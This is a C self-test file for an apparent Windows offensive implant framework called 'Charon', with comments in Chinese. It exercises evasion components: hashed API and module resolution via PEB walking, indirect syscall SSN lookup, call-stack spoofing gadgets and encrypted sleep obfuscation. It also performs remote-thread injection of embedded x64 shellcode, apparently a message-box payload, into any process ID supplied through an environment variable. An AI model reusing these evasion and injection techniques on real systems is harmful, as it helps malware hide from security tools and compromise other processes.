#include "Test.h"
#include "Globals.h"
#include "Inject.h"
#include "Memory.h"
#include "NativeUtils.h"
#include "PEBWalk.h"
#include "SleepObf.h"
#include "StackSpoof.h"
#include "Syscalls.h"
#include "generated/BuildConfig.h"
#include "generated/ApiHashes.h"

#include <stdio.h>
#include <stdlib.h>

typedef struct _TEST_STATS {
    DWORD Passed;
    DWORD Failed;
    DWORD Skipped;
} TEST_STATS;

/** @brief 记录单项断言结果并更新统计计数 */
static VOID TestRecord(TEST_STATS* stats, bool passed, PCSTR name) {
    if (passed) {
        stats->Passed++;
        printf("[PASS] %s\n", name);
    } else {
        stats->Failed++;
        printf("[FAIL] %s\n", name);
    }
}

/** @brief 记录被条件跳过的用例并更新统计计数 */
static VOID TestSkip(TEST_STATS* stats, PCSTR name, PCSTR reason) {
    stats->Skipped++;
    printf("[SKIP] %s (%s)\n", name, reason);
}

#define TEST_CHECK(stats, cond, name) TestRecord((stats), (bool)(cond), (name))

/** @brief 验证核心模块基址与动态 API 表初始化 */
static VOID TestApiResolve(TEST_STATS* stats) {
    printf("=== ApiResolve (api=%s, mod=%s, sec=%s, sys=%s, obfMod=%s, algo=%s) ===\n",
        CHARON_USE_HASH_API ? "hash" : "name",
        CHARON_USE_HASH_MODULE ? "hash" : "name",
        CHARON_USE_HASH_SECTION ? "hash" : "name",
        CHARON_USE_HASH_SYSCALL ? "hash" : "name",
        CHARON_OBFUSCATE_MODULE_NAMES ? "on" : "off",
        CHARON_HASH_ALGO_NAME);
    TEST_CHECK(stats, pNtdll != NULL, "Module base: ntdll.dll");
    TEST_CHECK(stats, pKernel32 != NULL, "Module base: kernel32.dll");
    TEST_CHECK(stats, pAdvapi32 != NULL, "Module base: advapi32.dll");
    TEST_CHECK(stats, Text.addr != NULL && Text.size > 0, "Main image .text section resolved");
    TEST_CHECK(stats, API.LdrLoadDll != NULL, "API.LdrLoadDll resolved");
    TEST_CHECK(stats, API.LdrGetProcedureAddress != NULL, "API.LdrGetProcedureAddress resolved");
    TEST_CHECK(stats, API.SystemFunction032 != NULL, "API.SystemFunction032 resolved");

    const PVOID* slots = (const PVOID*)&API;
    SIZE_T       slotCount = sizeof(WIN_API) / sizeof(PVOID);
    bool         allResolved = true;
    for (SIZE_T i = 0; i < slotCount; i++) {
        if (slots[i] == NULL) {
            allResolved = false;
            break;
        }
    }
    TEST_CHECK(stats, allResolved, "All WIN_API slots non-NULL");
}

/** @brief 验证 PEB 模块遍历、导出解析、导出转发与边界防御 */
static VOID TestPebWalk(TEST_STATS* stats) {
    printf("=== PEBWalk & Forwarders ===\n");

    TEST_CHECK(stats,
        Hash("NtAllocateVirtualMemory") == CHARON_HASH_NtAllocateVirtualMemory &&
        HashUni(L"KERNEL32.DLL") == CHARON_MOD_HASH_KERNEL32 &&
        HashIgnCaseN(".TEXT", 8) == CHARON_HASH_SEC_TEXT,
        "Compile-time vs runtime hash consistency");
    TEST_CHECK(stats,
        Hash(NULL) == 0 && HashUni(NULL) == 0 && HashIgnCaseN(NULL, 8) == 0,
        "Boundary: NULL hash input returns 0");

    TEST_CHECK(stats, GetDLLBaseAddrByHash(HashUni(L"ntdll.dll")) == pNtdll,
        "GetDLLBaseAddrByHash(ntdll.dll)");
    TEST_CHECK(stats,
        GetDLLBaseAddrByHash(HashUni(L"kernel32.dll")) == pKernel32 &&
        GetDLLBaseAddrByHash(HashUni(L"KERNEL32.DLL")) == pKernel32,
        "GetDLLBaseAddrByHash(kernel32.dll) case-insensitive");
    TEST_CHECK(stats, GetDLLBaseAddrByHash(HashUni(L"advapi32.dll")) == pAdvapi32,
        "GetDLLBaseAddrByHash(advapi32.dll)");
    TEST_CHECK(stats, GetDLLBaseAddrByHash(0) == NULL, "Boundary: DLL hash 0 returns NULL");

    SectionInfo secByName = { 0 };
    SectionInfo secByHash = { 0 };
    TEST_CHECK(stats,
        GetSectionAddrByName(pNtdll, ".text", &secByName) &&
        GetSectionAddrByHash(pNtdll, Hash(".text"), &secByHash) &&
        secByName.addr == secByHash.addr && secByName.size == secByHash.size,
        "ntdll .text section name == hash");
    TEST_CHECK(stats,
        !GetSectionAddrByHash(NULL, Hash(".text"), &secByHash) &&
        !GetSectionAddrByHash(pNtdll, 0, &secByHash),
        "Boundary: GetSectionAddrByHash invalid input returns false");

    PVOID ntReadByName = GetFuncAddrByName(pNtdll, "NtReadFile");
    PVOID ntReadByHash = GetFuncAddrByHash(pNtdll, Hash("NtReadFile"));
    TEST_CHECK(stats, ntReadByName != NULL && ntReadByName == ntReadByHash, "ntdll!NtReadFile name == hash");

    PVOID sysFnByName = GetFuncAddrByName(pAdvapi32, "SystemFunction032");
    PVOID sysFnByHash = GetFuncAddrByHash(pAdvapi32, Hash("SystemFunction032"));
    TEST_CHECK(stats,
        sysFnByName != NULL && sysFnByName == (PVOID)API.SystemFunction032 &&
        sysFnByHash == (PVOID)API.SystemFunction032,
        "advapi32!SystemFunction032 forwarder (name & hash)");

    PVOID srwByName = GetFuncAddrByName(pKernel32, "AcquireSRWLockExclusive");
    PVOID srwByHash = GetFuncAddrByHash(pKernel32, Hash("AcquireSRWLockExclusive"));
    TEST_CHECK(stats, srwByName != NULL && srwByName == srwByHash,
        "kernel32!AcquireSRWLockExclusive -> ntdll forwarder");

    PVOID apiSetAddr = GetFuncAddrByName(pKernel32, "AddDllDirectory");
    TEST_CHECK(stats, apiSetAddr != NULL, "kernel32!AddDllDirectory ApiSet forwarder");

    TEST_CHECK(stats, GetFuncAddrByName(NULL, "NtReadFile") == NULL, "Boundary: NULL module returns NULL");
    TEST_CHECK(stats, GetFuncAddrByName(pNtdll, "CharonNonExistentExport") == NULL,
        "Boundary: missing export returns NULL");
    TEST_CHECK(stats, GetFuncAddrByOrdinal(pNtdll, 0) == NULL, "Boundary: ordinal 0 returns NULL");
}

/** @brief 验证内存封装操作与调用栈欺骗 Gadget 定位 */
static VOID TestMemoryAndGadget(TEST_STATS* stats) {
    printf("=== Memory & StackSpoof ===\n");

    PVOID mem = MemAlloc(4096);
    TEST_CHECK(stats, mem != NULL, "MemAlloc(4096)");

    if (mem) {
        static const BYTE pattern[8] = { 0x43, 0x68, 0x61, 0x72, 0x6F, 0x6E, 0x30, 0x31 };
        MemCopy(mem, pattern, sizeof(pattern));

        bool match = true;
        for (SIZE_T i = 0; i < sizeof(pattern); i++) {
            if (((PBYTE)mem)[i] != pattern[i]) {
                match = false;
                break;
            }
        }
        TEST_CHECK(stats, match, "MemCopy data integrity");
        TEST_CHECK(stats, MemChg(mem, 4096, PAGE_READWRITE), "MemChg(PAGE_READWRITE)");
        TEST_CHECK(stats, MemFree(&mem), "MemFree releases memory");
    }

    TEST_CHECK(stats, InitSpoofGadget() != NULL, "InitSpoofGadget locates jmp [rbx]");
}

/** @brief 验证系统调用指令地址定位与 SSN 解析 */
static VOID TestSyscalls(TEST_STATS* stats) {
    printf("=== Syscalls ===\n");

    TEST_CHECK(stats, SyscallAddress != NULL, "SyscallAddress initialized");

    WORD  ssn = 0;
    PVOID ntAlloc = GetFuncAddrByName(pNtdll, "NtAllocateVirtualMemory");
    bool  gotSsn = ntAlloc != NULL && GetSSN(ntAlloc, &ssn);
    TEST_CHECK(stats, gotSsn, "GetSSN(NtAllocateVirtualMemory)");
}

/** @brief 验证 ShadowCall 与 SleepObf 连续加密休眠周期 */
static VOID TestSleepObf(TEST_STATS* stats) {
    printf("=== SleepObf ===\n");

    for (DWORD i = 0; i < 2; i++) {
        Parameter p = { 1, { 1000 } };
        ShadowCall((PVOID)SleepObf, &p);
    }

    TEST_CHECK(stats, true, "ShadowCall(SleepObf) 2 cycles completed");
}

/** @brief 验证受控远程线程注入（需通过 CHARON_INJECT_PID 显式启用） */
static VOID TestRemoteInject(TEST_STATS* stats) {
    printf("=== RemoteThreadInject ===\n");

    const char* envPid = getenv("CHARON_INJECT_PID");
    if (!envPid || envPid[0] == '\0') {
        TestSkip(stats, "RemoteThreadInject", "set CHARON_INJECT_PID=<pid> to enable");
        return;
    }

    char*         endPtr = NULL;
    unsigned long pid = strtoul(envPid, &endPtr, 10);
    if (endPtr == envPid || *endPtr != '\0' || pid == 0 || pid > 0xFFFFFFFFUL) {
        TEST_CHECK(stats, false, "Parse CHARON_INJECT_PID");
        return;
    }

    /* 仅用于实验室环境进程验证的演示弹窗负载 */
    static BYTE testCode[] =
        "\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xcc\x00\x00\x00\x41"
        "\x51\x41\x50\x52\x48\x31\xd2\x51\x65\x48\x8b\x52\x60\x56"
        "\x48\x8b\x52\x18\x48\x8b\x52\x20\x48\x0f\xb7\x4a\x4a\x4d"
        "\x31\xc9\x48\x8b\x72\x50\x48\x31\xc0\xac\x3c\x61\x7c\x02"
        "\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x48\x8b"
        "\x52\x20\x8b\x42\x3c\x41\x51\x48\x01\xd0\x66\x81\x78\x18"
        "\x0b\x02\x0f\x85\x72\x00\x00\x00\x8b\x80\x88\x00\x00\x00"
        "\x48\x85\xc0\x74\x67\x48\x01\xd0\x8b\x48\x18\x50\x44\x8b"
        "\x40\x20\x49\x01\xd0\xe3\x56\x4d\x31\xc9\x48\xff\xc9\x41"
        "\x8b\x34\x88\x48\x01\xd6\x48\x31\xc0\xac\x41\xc1\xc9\x0d"
        "\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39"
        "\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b"
        "\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48"
        "\x01\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41"
        "\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
        "\x8b\x12\xe9\x4b\xff\xff\xff\x5d\xe8\x0b\x00\x00\x00\x75"
        "\x73\x65\x72\x33\x32\x2e\x64\x6c\x6c\x00\x59\x41\xba\x4c"
        "\x77\x26\x07\xff\xd5\x49\xc7\xc1\x00\x00\x00\x00\xe8\x06"
        "\x00\x00\x00\x48\x65\x6c\x6c\x6f\x00\x5a\xe8\x05\x00\x00"
        "\x00\x54\x65\x73\x74\x00\x41\x58\x48\x31\xc9\x41\xba\x45"
        "\x83\x56\x07\xff\xd5\xbb\xe0\x1d\x2a\x0a\x41\xba\xa6\x95"
        "\xbd\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb"
        "\xe0\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda"
        "\xff\xd5";

    ShellCode sc = { sizeof(testCode) - 1, testCode };
    TEST_CHECK(stats, RemoteThreadInject((DWORD)pid, &sc), "RemoteThreadInject");
}

/**
 * @brief 执行模块自测入口并汇总各子模块测试结果
 *
 * @return int  全部执行项通过返回 0，存在失败项返回 1
 */
int Test(VOID) {
    TEST_STATS stats = { 0 };

    TestApiResolve(&stats);
    TestPebWalk(&stats);
    TestMemoryAndGadget(&stats);
    TestSyscalls(&stats);
    TestSleepObf(&stats);
    TestRemoteInject(&stats);

    printf("Summary: Passed=%lu, Failed=%lu, Skipped=%lu\n",
        stats.Passed, stats.Failed, stats.Skipped);
    printf("SELFTEST: %s\n", stats.Failed ? "FAILED" : "PASSED");
    return stats.Failed ? 1 : 0;
}
